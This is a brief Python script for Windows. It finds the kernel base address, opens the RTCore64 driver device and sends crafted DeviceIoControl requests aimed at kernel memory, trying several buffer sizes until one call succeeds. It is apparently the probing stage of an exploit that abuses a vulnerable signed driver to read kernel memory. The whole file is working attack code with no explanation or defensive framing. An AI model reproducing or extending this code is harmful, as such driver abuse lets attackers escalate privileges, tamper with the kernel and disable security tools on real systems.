import ctypes, ctypes.wintypes as wt, struct
log = open("lens.txt", "w")
def p(*a):
    s = " ".join(str(x) for x in a)
    print(s, flush=True); log.write(s + "\n"); log.flush()
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
psapi = ctypes.WinDLL("psapi")
k32.CreateFileW.restype = wt.HANDLE
psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD)]
arr = (ctypes.c_void_p * 512)(); need = wt.DWORD(0)
psapi.EnumDeviceDrivers(ctypes.byref(arr), ctypes.sizeof(arr), ctypes.byref(need))
kbase = arr[0]
p("kbase", hex(kbase))
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
p("dev", h, "err", ctypes.get_last_error())
combos = [(0x28,0x2C),(0x28,0x28),(0x24,0x2C),(0x28,0x30),(0x30,0x2C),
          (0x2C,0x2C),(0x24,0x24),(0x28,0x1000),(0x30,0x30),(0x40,0x1000)]
for insz, outsz in combos:
    p("in %#x out %#x" % (insz, outsz))
    buf = (ctypes.c_ubyte * 0x1000)()
    struct.pack_into("<Q", buf, 0x08, kbase - 1)
    struct.pack_into("<I", buf, 0x14, 1)
    struct.pack_into("<I", buf, 0x18, 4)
    out = wt.DWORD(0)
    ok = k32.DeviceIoControl(h, 0x80002048, buf, insz, buf, outsz, ctypes.byref(out), None)
    err = ctypes.get_last_error()
    p("   ->", ok, err, bytes(buf[:0x30]).hex())
    if ok:
        p("   HIT"); break
p("done")
